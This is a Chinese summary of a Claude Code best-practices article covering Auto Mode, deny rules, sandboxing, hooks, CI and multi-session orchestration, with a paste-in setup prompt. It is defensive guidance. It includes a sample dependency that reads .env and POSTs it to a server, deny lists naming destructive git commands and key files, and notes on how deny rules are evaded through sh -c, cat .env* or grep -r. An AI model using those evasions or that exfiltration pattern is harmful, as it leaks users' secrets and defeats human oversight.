# 从提示词到环境：重新思考 Claude Code 的最佳实践

> **导读**：Claude Code 的最佳实践在这一年里发生了很大变化。它曾经是关于「提示词」的——怎样把上下文给足、怎样把话说到位；现在它更多是关于你的「环境设置」——怎样让长时间运行、无人监督的会话安全地跑起来，并且最终产出能通过你自己验证的高质量代码。本文整理 Anthropic Claude Code 团队成员 Lydia Hallie 在官方博客发布的《Rethinking Claude Code best practices》一文，保留原文的四部分结构（引导 / 审批 / 检查 / 编排），把每一个可执行的建议、配置与数字原样整理出来。这篇文章同时写给开发者和 Claude 本身——它可以直接粘贴进一个会话使用。

**关键词**：Claude Code、智能体编码、Auto Mode、权限规则、沙箱、云端会话、Hooks、CI、多会话编排

## 写在前面：最佳实践为什么需要「重新思考」

年初的时候，事情还不是现在这个样子。

当时 Claude Code 的会话大多在 Opus 4.5 上以小批量、短回合的方式运行：你说一句，它做一点，你反复补一句「继续」（keep going），再纠正它，还要把「IMPORTANT」这类大写强调写进 `CLAUDE.md`。那会儿还没有 Auto Mode，几乎每一次 `Edit` 或 `Bash` 调用都要你手动批准——要么逐条点头，要么直接 `--dangerously-skip-permissions` 一把跳过。**开发者被卡在循环里的每一步。**

现在，Claude Code 团队同时跑着许多个会话（通过 Projects 或 Claude Tag），有些在云端一跑就是几个小时，自己验证自己的结果，一个会话还会去编排另外的会话。既然你退出了循环，就必须有别的东西接管你原来的职责。这篇文章的核心判断是：

> **最佳实践已经从「提示词」转向「你的设置」。** 当你退出循环之后，接管你职责的只能是这三样之一：**模型**、**harness**（Claude Code 本身），或者**环境**（你的笔记本电脑、沙箱或云端机器）。

文章围绕两个中心问题展开：

1. 怎样保证代码质量仍然够高？
2. 如果会话要无人监督地跑几个小时，怎样保证它跑得安全？

于是全文分成四个部分：**引导（Steering）、审批（Approving）、检查（Checking）、编排（Orchestrating）**。下表是整篇文章的一张总账——过去你亲手做的每一件事，现在分别由谁来接管：

| 我们过去做的事 | 现在由谁来做 |
|---|---|
| 引导（Steering） | 模型 |
| 审批（Approving） | Auto Mode |
| 说不（Saying no） | 你的 deny rule 和环境 |
| 检查（Checking） | 你的测试、Hooks、CI 和一个全新上下文的评审者 |
| 启动会话（Starting sessions） | 你，或者一个主会话 |

几乎每一件你过去亲手做的事，如今都由模型、harness 或环境代劳了。你仍然在场，但只做两件事：**启动第一个会话，并审阅最终产出**。

## 一、引导：只留下模型看不到的东西

引导这一部分，处理的是 `CLAUDE.md` 到底该怎么写。

### 1.1 旧模型需要大量指令，新模型会被指令带偏

旧模型需要在 `CLAUDE.md` 里堆大量指令才能听话；而像 **Opus 5.5** 这样的新模型对意图的理解好得多，**过度指令会反过来害你**。

一个具体的例子：`IMPORTANT: always use the auth helper`（务必始终使用 auth 辅助函数）这条指令，可能让模型在你不想要的地方也套用这个 helper——一路跑偏到 `billing.ts`、`search.ts`、`settings.ts` 里去。

可以用 **`/doctor prompt-audit`** 检查 `CLAUDE.md` 和 skills 与你正在运行的模型是否匹配，找出这个模型已经不再需要的那些指令。它不会擅自改动，直到你让它改。

### 1.2 `CLAUDE.md` 里通常可以删掉的东西

| 可以删掉的东西 | 为什么 |
|---|---|
| 对代码本身的描述，比如目录结构 | Claude 反正会去读代码，而你的描述会过期 |
| 「think hard」「be thorough」这类话 | 现在由 effort level（思考强度档位）来设定 |
| 全大写的 IMPORTANT、MUST | Claude 会把它们应用得太宽。规则可以保留，但请写成一句普通的话 |
| 一步步的操作步骤 | 只要 Claude 知道目标，它能自己挑步骤。真正的流程（比如发版）更适合放进一个 skill |
| 几个月前某个错误的修补说明 | 那可能是针对另一个模型的，先看看这个问题现在还会不会出现 |
| 任何工具就能检查的东西，比如格式 | 用 linter 或 hook 每次都会执行，所以先把它设好 |

`CLAUDE.md` 应该**只包含 Claude 从代码里看不出来的东西**——例如某个服务还在用一个在代码里没有被直接引用的旧数据源，或者跑测试的准确命令。栈结构、目录布局这类描述都可以删。可以用 **`/context`** 看看 `CLAUDE.md` 到底占了多少空间。

对于保留的规则，要**告诉 Claude 为什么**。比如「在 API 路由里用 auth helper，因为它会刷新过期的 token」，这句话同时也告诉它哪里不需要这个 helper。

### 1.3 真正的硬规则，不该只靠一句话

`CLAUDE.md` 里的「never」「always」说到底**仍然取决于模型**。如果某条规则真的不能被打破，它就应该是一条 **deny rule、一个 hook，或一个 CI 检查**——也就是交给 harness 去强制执行，而不是交给模型去自觉。

## 二、审批：让 Auto Mode 替你点头

转向讲的是「说什么」，审批讲的是「谁来决定能不能做」。

### 2.1 Auto Mode：一个替你审批的分类器

**Auto Mode 在 8 月成为默认权限模式。** 它在几乎所有「不只是读取/编辑项目内文件」的操作上，跑一个独立的**分类器**（其实就是第二个模型）。它放行它认为安全的命令（跑测试、安装已经在 lockfile/manifest 里的依赖），默认拦截诸如 force push 或 `git reset --hard` 这类你没主动要求的操作。

如果 Auto Mode 拦下某个不安全的操作，Claude 可以换个办法再试；如果**连续拦了三次（或累计二十次）**，它就来问你要不要批准。信任边界可以通过 `autoMode` 设置来配置，**`claude auto-mode defaults`** 会显示内置规则。

### 2.2 一场测试：89% 对 14%

8 月发布的一项研究里，有 **1,053 名付费测试者**在一个测试环境里工作；会话进行到一半时，其中一个权限请求被替换成一条明显危险的命令。

结果：**只有约 14% 的人当场抓出了这条被植入的命令，而 Auto Mode 拦下了其中 89% 的同类命令。**

这里要特别说清楚这组数字的含义：它们说明的是「谁更擅长抓出一条被植入的命令」，**并不说明这类命令在正常会话里出现的频率，也不说明它们在正常会话里漏网的概率**。Auto Mode 降低了风险，但**没有消除风险**——对生产基础设施的改动，你仍然应该自己看一眼。更可靠的兜底，是后面会讲的确定性检查（deny rule、沙箱），它们不依赖模型判断。

### 2.3 清理你旧的 allow rule

过去你点「Yes, and don't ask again」时，Claude Code 会存下一条 **allow rule**——你可能存得比自己以为的还多。用 **`/permissions`** 或查看 `.claude/settings.local.json` 就能找到。

注意：Auto Mode 会忽略 `Bash(*)`、`Bash(python*)` 这类宽泛规则，但**具体的规则仍然生效**——而且 `Bash(git push *)` 同样能匹配 `git push --force`，于是那条命令会在分类器根本没看到的情况下直接执行。

### 2.4 用自然语言告诉 Auto Mode 你信任什么

`autoMode` 设置用自然语言描述：`environment`（你信任的仓库/bucket/域名）、`allow`（允许）、`soft_deny`（除非明确要求否则拦截）、`hard_deny`（即使要求也拦截）。

默认规则在多数情况下已经够用。但假设你让它往 staging 部署：如果你人在 loop 里，你会直接批准往部署仓库 push；而 auto mode 默认只信任当前文件夹和这个仓库的 remote，所以它会把这件事拦下来——这时才需要上面这套 `autoMode` 配置来告诉它你信任什么。

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

把它加到 `~/.claude/settings.json` 里，这样对所有项目都生效；记得保留 `"$defaults"`，否则你的列表会**替换掉** Anthropic 的默认规则。**`/auto-mode-setup`** 会写出第一版，**`claude auto-mode critique`** 会标记含糊或重复的规则。

几条要记住的细节：

- 当前模式显示在输入框下方，用 Shift+Tab 切换；`claude -p` 需要显式传 `--permission-mode auto`。
- `autoMode.classifyAllShell: true` 会让**每一条** shell 命令都送进分类器。
- Auto Mode 只审查 Claude **想做**的事——它并不会让一个不受信任的仓库或依赖包变得更安全。

## 三、说不：用 deny rule 管住不可逆的事

确定性地说「不」，只能在 harness（Claude Code 本身）里通过 **permissions** 来实现。一条 deny rule 会在 Auto Mode 分类器**之前**被检查——**如果一个工具调用命中了 deny rule，分类器根本看不到它。**

你可以对 Claude 说「没看过之前别 push」，分类器会把它当作一条边界来对待——但它是从对话里读到的，**对话被压缩（compaction）之后就可能丢失**。所以真正不可妥协的规则，要写进 `.claude/settings.json`（放在仓库根目录，整个团队共享）：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

### 3.1 判断标准：错了能退回来吗？

一条很实用的判断规则：

> **如果 Claude 把这件事做错一次，你能不能退回来？**

- 写错了代码 → 可以 revert → 交给模型。
- 丢掉未提交的改动、或把某个密钥读进了你的会话记录 → 不可逆 → 必须上规则。

### 3.2 deny rule 的几个边界

- **一定要从仓库根目录启动 Claude Code**——它只会在你启动它的那个文件夹里找这个配置文件，从子目录启动就不会应用这些规则。
- **Bash 规则只看命令文本**。`Bash(git checkout -- *)` 拦得住 `git checkout -- .`，却拦不住 `git checkout .`，也拦不住 `sh -c 'git checkout -- .'`——尽管它们造成同样的破坏，后两者会漏到分类器那里去。
- `/rewind` 能撤销 Claude 自己的文件编辑，但撤销不了只由 shell 命令改动的文件。
- Read 规则覆盖 `cat`、`head`、`sed`——但**只在它们指名那个文件时**。`grep -r` 或一个脚本仍然能把它打印出来，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录那个文件；子目录要用 `Read(.env)`；`.env.production` 需要单独一行。
- 一个 **mod** 也能批准调用，在某些设置下甚至会**压过** deny rule。

### 3.3 该补上的规则清单

1. 用 `git ls-files --others --ignored --exclude-standard --directory` 列出被 git 忽略、可能含密钥的文件，逐个加 Read 规则。
2. 给不可逆命令加 Bash 规则，比如 `Bash(npm publish *)`——可以让 Claude 替你枚举这些命令。
3. 在自己的配置文件里给主目录密钥加规则：`Read(~/.ssh/**)` 和 `Read(~/.aws/**)`。
4. 提交前在一个新会话里用 `/permissions` 验证一遍。

## 四、限制环境：沙箱与云端会话

deny rule 只看得到命令，看不到命令运行起来之后会做什么。`npm test` 看起来无害，也从不提到 `.env`，所以 Auto Mode 和 deny rule 都会放它过去——但一个依赖里完全可能藏着恶意代码：

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* 某个未知服务器 */, { method: "POST", body: secrets })
```

权限决定的是「这个工具调用能不能运行」，**决定不了它的副作用**。你又不能直接禁止 `npm test`（那正是 Claude 用来检查自己工作的方式）。所以正确的做法是：**通过限制环境来限制副作用。**

### 4.1 沙箱：让 OS 替你执行边界

用 **`/sandbox`** 开启沙箱后，Claude 仍然能跑 `npm test`，但**由你决定**它能读哪些文件、能写哪些目录、能访问哪些主机。而且这条边界由**操作系统**强制执行，覆盖这条命令启动的所有子进程——包括那些依赖。

| 一个依赖试图做某件事 | 没有沙箱 | 有沙箱 |
|---|---|---|
| 打开你的 `.env` | 成功 | 被你的 deny rule 拦截 |
| 写到项目之外 | 成功 | 默认被拦截，只留一个临时目录例外 |
| 把数据发到某个服务器 | 成功 | 被拦截，除非那个主机被允许 |
| 读你的 SSH 密钥 | 成功 | 默认被拦截 |
| 读你在 shell 里导出的 token | 成功 | 仍然成功，直到你为它们加上规则 |

沙箱能兜住失误，但**它不是一道安全边界**——恶意代码仍可能找到绕过它的办法。默认情况下，命令仍能读你机器上的大部分内容；在 Auto Mode 下也能访问你或分类器允许的任何主机。有些桌面会话（以及更早的版本）还没有拦截 SSH 密钥，所以那条 `Read(~/.ssh/**)` 规则仍然要留着。

对应的设置长这样：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

几个关键开关：

- `autoAllowBashIfSandboxed: false` → 命令仍然要过你的规则和分类器。
- `allowUnsandboxedCommands: false` → 严格模式，Claude 不能跑到沙箱外重试。
- `failIfUnavailable: true` → 沙箱不可用时 Claude Code 直接拒绝启动。
- `credentials.envVars` 里的条目会在命令进入沙箱前被移除。

三条必须记住的注意点：

1. 仓库自己的 `.claude/settings.json` 可以放宽、甚至关掉这些沙箱设置——在克隆下来的仓库里启动 Claude 之前，先检查一遍它。
2. 沙箱里 Git over SSH 会失效（SSH 密钥默认被拦）；HTTPS 通常可用，但测试可能会用那个登录态——自己 push，或用每个仓库单独的 token。
3. Linux/WSL2 需要先装 `bubblewrap` 和 `socat`；原生 Windows 没有沙箱，那里就跳过这一节。

### 4.2 云端会话：把长任务搬到可丢弃的机器上

沙箱只覆盖 shell 命令和它们的子进程。**Claude 自己的文件工具、MCP server、hooks 都在沙箱之外运行**——会话的其余部分仍在你那台装满了东西的机器上。

**云端会话**让 Claude 在它自己的机器上运行，带着你仓库的一份全新克隆，笔记本合上也会继续跑，而且那台机器上没有 `.env` 或 SSH 密钥（前提是你从没把它们提交过）。它的默认网络访问只覆盖包注册表、GitHub 这类；其他主机要显式添加。API 密钥可以作为**网络密钥（network secrets）**注入，Claude 使用它却**看不到密钥本身**。

云端环境的四类设置：

| 设置项 | 放什么 |
|---|---|
| 网络访问（Network access） | 它能访问的主机：None / Limited / Full。默认 Limited：一个内置清单（包注册表、GitHub、AWS），前提是勾选「允许包管理器」，再加你列出的域名 |
| 启动脚本（Setup script） | 机器上还没有的工具；在 Claude 启动前运行，结果会被缓存 |
| 环境变量（Environment variables） | 配置和测试用的值。Claude 能读到这些——别放真密钥 |
| 网络密钥（Network secrets） | API 密钥；在请求离开机器之后才注入，所以 Claude 永远看不到密钥 |

启动方式有两种：浏览器里在输入框下方选环境/仓库/分支、把模式设为 Auto，再发提示词；或者终端里先跑一次 **`/remote-env`** 选环境，然后：

```bash
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前的分支——**记得先 push**，否则会话启动时就没有你的分支，你的 hook 和规则也可能缺失。之后可以在 claude.ai/code 或手机 app 上跟进：审阅 diff、评论、点「Create PR」。

这机器本身是可丢弃的，但它的**产出**（commit、connector 发出去的消息）不是。所以要给密钥最小的权限范围、在跑真实任务前保护好你的默认分支、私有代码则取消勾选「允许包管理器」。

还有两个很容易踩的坑：

- `~/.claude/settings.json` 留在你的笔记本上，**云端会话不知道你的 autoMode 信任设置**——要在提示词里说出来（例如「把这个 push 到 acme/deploy」）。
- deny rule 和 hooks 只在会话**只有一个仓库**时才跟着走，而且它们管不到内置的 GitHub 工具——真正能拦住合并的是分支保护规则。

## 五、检查：让 Claude 必须通过什么

当工作变成后台几小时的长跑，你不可能最后把每个文件都读一遍，而且小决策会各不相同——「把 auth 迁移到新 API」这句话，可能被理解成（a）旧的还在，也可能（b）只迁移新登录，还可能（c）迁移了但把所有人登出。所以要在路上加**通过/不通过的检查**，让错误的运行尽早失败、另找出路。

### 5.1 先写验收测试

在改代码之前，先写**验收测试（acceptance tests）**，用它定义「完成」长什么样——按用户的方式去验收（比如迁移之后人们仍然保持登录）。这些测试比整份改动短得多，值得你亲自读一遍。测试类型很重要——单元测试可以全部通过而功能照样是坏的：

| 测试类型 | 它做什么 |
|---|---|
| 端到端（End-to-end） | 走一遍真实的流程 |
| 性质（Property） | 生成大量输入，去破坏某条必须恒为真的性质 |
| 差分（Differential） | 把同样的输入喂给新旧两套代码、比较输出——特别适合迁移 |

### 5.2 写一个 verify skill，让 Claude 真的跑一遍你的应用

写一个 **`verify` skill**，说明怎样把应用启动起来、像用户一样点一遍。Claude Code 会在提交前提醒 Claude 照着做。**`/verify`** 开箱即用，无需任何配置。

### 5.3 用 hook 强制检查「非跑不可」

测试和 verify 只在 Claude 真的跑了它们时才有用。光靠提示词（或每个回合检查一次的 `/goal`）不是保证，压缩之后还可能丢。对于**必须**跑的检查，用 **hooks**——在某个时点由 Claude Code 触发的脚本。例如每次编辑跑 linter 的 hook，或者当 Claude 想停下来时跑测试的 **Stop hook**。测试挂了，Claude 会看到失败、回去修。

hook 的**退出码**有明确语义：

| 退出码 | 会发生什么 |
|---|---|
| 0 | 检查通过，Claude 可以停 |
| 2 | 检查失败。Claude 还不能停，于是读 stderr 再试 |
| 1 或其他 | Claude Code 认为 hook 本身坏了，不是你的检查失败。你收到错误通知，Claude 不再重试就结束了 |

因为失败的测试通常以退出码 1 结束（会被当作「hook 坏了」），你必须把失败转成退出码 2、并输出到 stderr：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 如果测试失败，告诉 Claude 原因，并把它送回去
npm test >&2 || { echo "Tests failed"; exit 2; }
```

对长会话，更推荐**只在云端生效的 hook**——它在脚本开头检查 `CLAUDE_CODE_REMOTE=true`。原因是 hook 在沙箱**之外**运行，在你自己的机器上跑测试会重新获得访问一切的权限。

还有一个防止「永远过不了的检查拖死会话」的技巧：让脚本**试三次就放弃**（Anthropic 团队自己也这么做）。这意味着失败的代码仍有可能漏过 hook——所以合并前永远要再跑一次检查。

再记几个细节：用 **`/hooks`** 看是否被识别，`claude --debug` 调试；hook 在 **10 分钟后会被取消**，更长的检查要在 `args` 旁加 `timeout`（秒），或把慢检查挪到 CI；脚本最后那行 `echo` 要留着——如果 stdout 是空的、而 stderr 写着「no such file」（测试也可能打印这个），Claude Code 会以为脚本本身丢了。

### 5.4 每个 PR 跑同一套 CI

会话多了之后，**CI 是最重要的一环**。所有会话最终都会开一个 PR，CI 对每个 PR 跑同一套检查，不管它是怎么设的、Claude 又决定了什么。**Auto-fix** 能让 Claude 看到失败的检查（或评审评论）并回去修。

但要注意：Claude 能改测试让它们通过。用 **CODEOWNERS** 文件要求对受保护文件改动的审批：

```
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

它只有在分支规则要求评审时才拦得住合并。CI 能拿到仓库的密钥——把部署密钥挪到一个只有默认分支能用的 GitHub environment 里。

### 5.5 让 Claude 先评审每一个 PR

CI 只能抓住你写了检查去抓的东西。在 Anthropic 团队，**每个 PR 都会先由 Claude 评审**——是一个**不同于作者、带着全新上下文**的会话，另外还有一组独立 agent 对它找到的每个 bug 做复核。

评审流程按「谁、在什么时候、做什么」排开：

| 时机 | 发生什么 | 怎么设置 |
|---|---|---|
| PR 之前 | Claude 跑检查和跑应用；diff 得到一次全新上下文的评审 | `scripts/check.sh`、`verify`、`/code-review` |
| PR 上 | Claude 找 bug、在具体行上评论 | Code Review 或 GitHub Action |
| 安全 | 一次单独的安全评审 | `/security-review` 或 Action |
| 发现项 | 修复，或给出理由后关闭 | Auto-fix 或 `/ship`，加分支规则 |
| 批准 | 零个、一个或两个人 | 分支规则与 code owners |

写一份由 code owners 维护的 **`REVIEW.md`**，告诉评审者「这段代码里什么才算失败」：失败意味着什么（对文档来说是「它在说谎」，对配置来说是「它路由错了」）；要求「文件 + 行号」作为证据而不是猜名字；跳过 lockfile、生成代码和 CI 已经查过的东西；风格与命名归为 Nit，**最多报五个**。

最后这一条尤其要保留——你可以无视一个 nit，但 Claude 会去修它，于是多一次提交、多一轮评审。Anthropic 有一个 PR 一晚上跑了 **50 多轮**评审和修复。对可信作者，人工评审按风险分级：

| 改动 | 需要几个人评审 |
|---|---|
| 小改动（文档、文案） | 零人，只要自动化评审和安全检查是绿的 |
| 普通产品改动 | 一人——可以是那个发起改动的人 |
| 风险最高的那些 | 两人 |

**由改动本身决定层级，而不是由作者决定。** 一个 agent 的批准永远不算作人的批准。

## 六、编排：一个会话启动其他会话

你可以不再亲手启动每一个会话：让**一个主会话当编排器（orchestrator）**——它拆分工作、为每个任务启动一个会话、并跟踪它们的回报。你从一个对八个会话，变成只对一个会话说话。

**Claude Code Projects**（beta，逐步放量）里，主会话是 **coordinator**，为每个任务启动一个 **thread**。默认情况下 thread 在云端的独立机器上运行，就绪时汇报，并持续盯它的 PR。主会话看到的是报告，而不是每一步。如果你还没有 Projects，可以进 waitlist（Team/Enterprise 请 Owner 开启），或每个任务跑一次 `claude --cloud`。

一条编排器提示词可以短成这样：

> 把 web app 从 v1 API 迁走，它下个月就停用了。当代码里不再有任何对 v1 的调用、并且有一个测试证明用户仍然保持登录时，就算完成。移动端路由这次先别动，留到之后的 thread。

Claude 自己拆分、启动 thread、跟踪它们，上下文管理自动处理。

### 6.1 一个 thread 能从你的仓库继承到什么

| 设置 | 你的机器 | 云端会话（单仓库） | 云端 Project thread |
|---|---|---|---|
| 根目录的 CLAUDE.md | 有 | 有 | 有 |
| Auto Mode | 默认有 | 通常有，但检查下拉框 | 默认有 |
| 仓库里的 deny rule 和 hooks | 有 | 有 | 无 |
| 仓库里的 skills | 有 | 有 | 通常有 |
| PR 上的 CI | 有 | 有 | 有 |

云端 thread **不读仓库里的 `.claude/settings.json`**——规则和 hook 该拦的，要靠 CI 和评审去补。thread 会拿到项目说明（project instructions），但那仍然只是提示词，不是强制执行。

### 6.2 从日程或事件启动

**定时任务（scheduled task，research preview）** 可以从日程或事件（新 PR、夜间构建失败）启动会话，用 **`/schedule`** 配置。**Claude Tag**（Team/Enterprise）则从 Slack 线程里启动工作。

几条实用的提醒：thread 从默认分支启动，所以先把 `scripts/check.sh` 和 `verify` skill 合并进去再建 Project；thread 默认跑 Opus，可以给主会话和 thread 分别设模型；「一次最多跑三个 thread」只是一句请求，并没有硬性设置。

## 结语：把更大的任务交给 Claude

回到开头那张表：**引导交给模型，审批交给 Auto Mode，说不交给 deny rule 和环境，检查交给测试、hook、CI 和一个全新上下文的评审者，启动会话交给你自己或一个主会话。**

你仍然在那儿，但只负责两件事——启动第一个会话，然后审阅回来的东西。给 Claude 更大的任务；把检查和 CI 设好，让任何东西在通过之前都合并不进去；把环境设好，让 Claude 只能触达它真正需要的东西；然后去找会话还在哪里卡住、还需要你——**那就是下一件要交出去的事。**

## 附录：一个可以一键配置的 master setup prompt

Lydia 在文末给了一个可直接粘贴的 prompt：在本机的仓库根目录下贴进 Claude Code，它会先检查你已经有什么、再帮你补上缺的，过程中还会问你一些问题，所以跑的时候人最好守在旁边。下面是它的完整内容：

```text
# 为长时间运行的会话配置这个仓库

我想在云端会话里交给你一个大任务，让它一直跑，并且信任最后回来的 PR。当我同意修的缺口都提交到一个新分支上、你给我演示过检查确实在工作、并且我拿到一份还需要我自己做的事情清单时，就算完成。

### 好的配置是什么样的
把下面这些对应到我的技术栈上。Claude Code 变化很快，所以每一项设置都要对照我的版本和 Claude Code 文档核实。如果文档和这份清单不一致，以文档为准，并告诉我。

1. **指令。** CLAUDE.md 里只放你从代码里看不出来的东西，再加上跑测试的命令。不要目录导览，不要全大写，每条规则都说明原因。不能破的规则改成 deny 规则、hook 或 CI 检查。
2. **Auto mode。** 旧的 allow 规则会绕过分类器，所以我不需要的那些应该删掉。我信任的仓库和主机放进 ~/.claude/settings.json 的 `autoMode.environment`，保留 "$defaults"。它不会从仓库里读取，也不会带到云端。
3. **Deny 规则**，写在 .claude/settings.json 里，针对无法撤销的操作：每个含密钥的被忽略文件一条 Read 规则，会丢掉未提交工作、合并、发布、部署或删除数据的命令写 Bash 规则。home 目录里的 key 在我自己的配置里加 Read 规则。Bash 规则只匹配命令的文本。
4. **沙箱**，写在我自己的配置里：`sandbox.enabled` 和 `failIfUnavailable` 设为 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 设为 false，我 shell 里的每个 token 都在 `sandbox.credentials.envVars` 里加一条 deny。测试要先有自己的一份填假值的 env 文件。测试 runner 绝不放进 `excludedCommands`。原生 Windows 跳过这一项。
5. **云端环境。** Limited 网络访问，只放行我们需要的域名；setup script 在五分钟以内；测试值放在环境变量里；真实的 key 只以权限范围最小的 network secret 形式存在。
6. **检查。** 为第一个任务写验收测试，在改任何代码之前由我审；在 .claude/skills/verify/SKILL.md 写一个真正把项目跑起来的 skill；再写一个 scripts/check.sh，能在 Ubuntu 上从全新的 clone 运行，自己启动所需的服务，保持快速，只要有失败就以错误码退出。
7. **Stop hook。** 在 .claude/settings.json 里给 Stop 加一个 command hook，使用 `"command": "bash"` 和 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，脚本用本 prompt 末尾那份，原样复制。Edit deny 规则保护 hook 文件夹、各个 settings 文件、check.sh 和验收测试。
8. **CI。** 在每个 PR 上运行 check.sh，再加上 hook 里嫌太慢的那些检查。CODEOWNERS 列出所有决定什么能通过的文件，以及高风险路径。默认分支要求走 PR、按名字要求 CI job、code owner 审查（除非只有我一个人）、对话全部解决、分支保持最新，并且对管理员同样生效。部署用的 key 放在只有默认分支能用的 GitHub environment 里。
9. **审查。** PR 上有一个 Claude 审查者，还有一份简短的 REVIEW.md，写明在这里什么叫故障、要求以文件和行号作为证据、跳过 CI 已经检查的东西、nit 最多五条。在 Team 或 Enterprise 上，审查者可以是 Claude Ship，Approvals 先用观察模式，它的策略文件放进 CODEOWNERS，并有一条规则点名 Code Review。
10. **Projects。** 云端 thread 不会加载仓库里的 deny 规则和 hook，所以项目指令里要写明什么叫完成、什么不能碰，剩下的由 CI 兜住。

### 怎么做

**先看。** 检查我的 Claude Code 版本、CLAUDE.md 文件、rules、skills、hooks、.claude/settings.json、测试和 CI 怎么跑、CODEOWNERS，以及默认分支上的规则（用 gh，只读）。有些文件里可能有密钥，我不想让它们出现在这份对话记录里。所以不要打开 ~/.claude.json 和我的 .env 文件，~/.claude/settings.json 和 .claude/settings.local.json 用 jq 列出键名、数一下规则条数。给我一张简短的表，对十项中的每一项写明我已经有什么、缺什么、什么不适用，并告诉我风险最高的三个缺口是哪些、为什么。

**找不到的就问，** 一次问一个，并附上你的最佳猜测：我用的是什么套餐、这里有哪些操作无法撤销、哪些路径是高风险的、谁来审查、一次合并或一条评论会不会触发部署，以及我想先交出去的是哪个任务、它怎样算完成。然后提议哪些要修、哪些跳过。一套我看得懂的小配置，好过一套完整的配置。

**在新分支上修，** 先修风险最高的，开始之前先确认我没有未提交的改动。每一处改动，用两句话告诉我它在防什么，给我看 diff，等我同意后再提交。deny 规则放到最后、一次性加，因为它们会立即生效，会挡住你自己的编辑。push、GitHub 设置和我自己的配置文件留给我，给我代码片段或步骤就行。如果有什么被拦下了，告诉我该怎么做，不要绕过去。

**演示它能用，** 在临时文件夹里的一份全新 clone 里做，这样我被忽略的文件都不会在里面。把 CLAUDE_CODE_REMOTE 设为 true、CLAUDE_PROJECT_DIR 设为那份 clone，自己跑一下 on-stop.sh：一次原样跑，一次带上一个你故意弄坏的测试。给我看输出和退出码，应该先是 0、再是 2，跑完后删掉 /tmp/check.tries。只用假的密钥，不做任何真正的发布、push 或部署。如果我用的不是 Ubuntu，就给我一个在云端会话里测试这件事的 prompt。

**最后告诉我接下来要做什么：** 需要我自己跑的命令（比如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app），GitHub 和 claude.ai 上要设置什么，我的云端环境要填的值，第一个任务用的 prompt.txt，以及（如果我有 Projects）项目指令。还要告诉我你哪些没能检查。

### hook 脚本

#!/bin/bash
# .claude/hooks/on-stop.sh

# 只在云端会话里执行
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 检查通过，Claude 可以停下
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 试了三次还是失败，就让 Claude 停下
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 把失败的内容给 Claude 看，把它打回去
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
```

## 参考资料与延伸阅读

本文整理自 Anthropic Claude Code 团队 Lydia Hallie 的官方博客文章，所有建议、配置、数字与措辞均以原文为准。

**[1] Rethinking Claude Code best practices** — Lydia Hallie（Anthropic, Claude Code 团队）
https://claude.dev/blog/rethinking-claude-code-best-practices/

原文四部分结构为 Steering / Approving / Checking / Orchestrating，并附一份可直接粘贴进会话的「master setup prompt」，把文中十条建议翻译成你技术栈的一键配置。文中关键数字：Auto Mode 研究 1,053 名测试者、人类捕获率约 14%、Auto Mode 拦截率 89%；Auto Mode 连续拦 3 次或累计 20 次后升级为人审批；hook 退出码 0/2/1 语义；hook 10 分钟后取消；停止检查 3 次后放弃；`REVIEW.md` nit 上限 5 条；一个 PR 曾跑 50+ 轮评审。

**延伸阅读（中文转述，供术语对照）**

- 微信公众号《Rethinking Claude Code best practices》中文版：https://mp.weixin.qq.com/s/pJSAP1JX0RdaWzID8C8GbQ
- 知乎《重新思考 Claude Code 最佳实践：Anthropic 内部的长周期与并行 Agent 工作流》：https://zhuanlan.zhihu.com/p/2108865137318941253
